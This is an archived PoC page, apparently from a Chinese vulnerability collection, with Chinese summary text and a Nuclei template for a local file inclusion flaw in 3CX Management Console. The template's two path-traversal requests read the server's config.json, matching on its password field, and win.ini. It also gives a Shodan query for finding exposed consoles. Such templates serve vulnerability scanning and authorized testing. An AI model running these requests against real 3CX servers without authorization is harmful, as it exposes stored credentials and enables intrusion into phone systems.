---
title: '3cx-management-console: 3CX Management Console - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 3cx
product: 3CX Management Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/3cx-management-console.yaml
biupoc_url: https://poc.biu.life/ti/2Zj55H8TqrVOfS_oyHFcptGw24zPiZIm5QMFtJuWbZlkaIOTJdmljsCddDiZ8C5EDRsO-OWtSSXRRAXo8k9phr3YfKrei6Z3zdd_M2epSPU
references:
- https://s4e.io/tools/3cx-management-console-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/3cx-management-console.yaml
- https://medium.com/@frycos/pwning-3cx-phone-management-backends-from-the-internet-d0096339dd88
- https://www.praetorian.com/blog/3cx-phone-system-local-privilege-escalation-vulnerability/
- https://www.exploit-db.com/exploits/42991
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/3cx-management-console.yaml
- https://www.praetorian.com/advisories/3cx-phone-system-windows-lpe/
---

# 3cx-management-console: 3CX Management Console - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2Zj55H8TqrVOfS_oyHFcptGw24zPiZIm5QMFtJuWbZlkaIOTJdmljsCddDiZ8C5EDRsO-OWtSSXRRAXo8k9phr3YfKrei6Z3zdd_M2epSPU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3CX Management Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

3CX Management Console is vulnerable to local file inclusion.

## PoC

```yaml
id: 3cx-management-console

info:
  name: 3CX Management Console - Local File Inclusion
  author: random-robbie
  severity: high
  description: 3CX Management Console is vulnerable to local file inclusion.
  reference:
    - https://medium.com/@frycos/pwning-3cx-phone-management-backends-from-the-internet-d0096339dd88
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
    cpe: cpe:2.3:a:3cx:3cx:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: http.title:"3CX Phone System Management Console"
    product: 3cx
    vendor: 3cx
  tags: 3cx,lfi,voip,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/Electron/download/windows/..\..\..\Http\webroot\config.json'
      - '{{BaseURL}}/Electron/download/windows/\windows\win.ini'

    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "CfgServerPassword"
          - "CfgServerAppName"
        condition: and

      - type: word
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
# digest: 480a00453043021f57d4878d9634fd144b5157eea19eb480662cff120b35d146a0999239aca05f02204649c46a02526346989810e12a984547a081d1197fc410d38192389096dd9208:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3cx-management-console-3cx-management-console-local-file-inclusion.yaml`](../../pocs/2025/2025_3cx-management-console-3cx-management-console-local-file-inclusion.yaml)


## 参考链接

- https://s4e.io/tools/3cx-management-console-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/3cx-management-console.yaml
- https://medium.com/@frycos/pwning-3cx-phone-management-backends-from-the-internet-d0096339dd88
- https://www.praetorian.com/blog/3cx-phone-system-local-privilege-escalation-vulnerability/
- https://www.exploit-db.com/exploits/42991
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/3cx-management-console.yaml
- https://www.praetorian.com/advisories/3cx-phone-system-windows-lpe/
